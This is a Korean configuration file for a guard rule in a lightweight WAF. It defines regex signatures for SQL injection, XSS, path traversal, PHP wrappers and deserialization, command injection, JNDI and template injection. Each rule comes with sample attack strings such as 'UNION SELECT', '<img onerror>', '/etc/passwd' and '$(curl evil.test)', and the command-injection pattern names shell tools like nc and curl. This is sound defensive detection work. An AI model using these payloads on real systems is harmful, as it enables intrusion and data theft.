---
id: G05
title: 공격 시그니처 탐지 (경량 WAF)
kind: guard
mode: monitor
owasp: A05
---
입력을 정규화(다중 URL 디코딩, HTML 엔티티, SQL 주석, 공백, 대소문자)한 뒤 점수를 합산한다.

- **보조 계층이다.** 시그니처는 우회될 수 있다. 실제 방어는 G06(출력 인코딩)·G07(바인딩)·G09·G10이 한다.
- 기본값은 `monitor`(기록만). 운영 로그로 오탐을 확인하고 예외를 정리한 뒤 `enforce`로 바꾼다.
- 규칙마다 `bad`/`good` 예시가 필수이며 빌드와 양쪽 언어 테스트에서 검증된다.

```json guard
{
  "threshold": 5,
  "exemptFields": ["password", "passwd", "new_password", "_csrf"],
  "headers": ["user-agent", "referer"],
  "rules": [
    { "id": "sqli-union", "score": 5, "pattern": "\\bunion(?: all| distinct)? ?\\(? ?select\\b", "bad": ["1 UNION/**/SELECT pw FROM users", "1 /*!50000union*/ all select 1"], "good": ["student union elections"] },
    { "id": "sqli-tautology", "score": 5, "pattern": "['\"\\)] ?(?:or|and|\\|\\|) ?\\(? ?['\"]?([a-z0-9_]{1,32})['\"]? ?(?:=|like) ?['\"]?\\1\\b|\\b(?:or|and) (\\d{1,10}) ?= ?\\2\\b", "bad": ["' OR '1'='1", "1 or 1=1", "%27%20or%201%3D1--"], "good": ["O'Brien and sons", "a=1 or b=2"] },
    { "id": "sqli-time", "score": 5, "pattern": "\\b(?:pg_)?sleep ?\\( ?\\d+ ?\\)|\\bbenchmark ?\\( ?\\d+ ?,|\\bwaitfor delay\\b", "bad": ["1 AND SLEEP(5)", "'; WAITFOR DELAY '0:0:5'"], "good": ["sleep (8 hours) matters"] },
    { "id": "sqli-stacked", "score": 5, "pattern": "; ?(?:(?:drop|alter|truncate) (?:table|database)|delete from|insert into)\\b", "bad": ["1; DROP TABLE users"], "good": ["drop the table; then sit"] },
    { "id": "xss-script", "score": 5, "pattern": "< ?\\/?script\\b", "bad": ["<ScRiPt>alert(1)</script>", "%253Cscript%253E", "&#60;script&#62;"], "good": ["movie script < 10 pages"] },
    { "id": "xss-handler", "score": 5, "pattern": "<[a-z][^>]{0,200}\\bon[a-z]{3,24} ?=", "bad": ["<img src=x onerror=alert(1)>", "<svg/onload=alert(1)>"], "good": ["price < 5 online = yes"] },
    { "id": "xss-uri", "score": 3, "pattern": "\\b(?:java|vb)script ?:|\\bdata:text\\/html\\b", "bad": ["javascript:alert(1)"], "good": ["learn javascript today"] },
    { "id": "path-traversal", "score": 5, "pattern": "(?:\\.\\.[\\/\\\\]){2,}|\\/etc\\/(?:passwd|shadow)\\b|\\/proc\\/self\\/", "bad": ["..%2f..%2fconfig", "/etc/passwd"], "good": ["wait... / okay", "../readme"] },
    { "id": "php-wrapper", "score": 5, "pattern": "\\b(?:php|phar|expect|zip|glob):\\/\\/", "bad": ["php://filter/convert.base64-encode/resource=index"], "good": ["https://php.net/manual"] },
    { "id": "php-object", "score": 5, "pattern": "(?:^|[;{}])[oc]:\\+?\\d{1,6}:\"[a-z_\\\\]", "bad": ["O:8:\"Exploit_\":0:{}"], "good": ["ratio 2:3:\"x\""] },
    { "id": "cmd-injection", "score": 5, "pattern": "(?:;|\\||&&|\\$\\(|\\x60) ?(?:cat|curl|wget|nc|bash|sh|whoami|powershell|python3?|perl)\\b", "bad": ["8.8.8.8; cat /tmp/x", "$(curl evil.test)"], "good": ["my cat & dog"] },
    { "id": "jndi", "score": 5, "pattern": "\\$\\{ ?(?:jndi|lower|upper):", "bad": ["${jndi:ldap://x/a}"], "good": ["${name}"] },
    { "id": "ssti", "score": 5, "pattern": "\\{\\{.{0,100}(?:\\d ?\\* ?\\d|__class__|constructor).{0,100}\\}\\}", "bad": ["{{7*7}}"], "good": ["{{name}}"] }
  ]
}
```
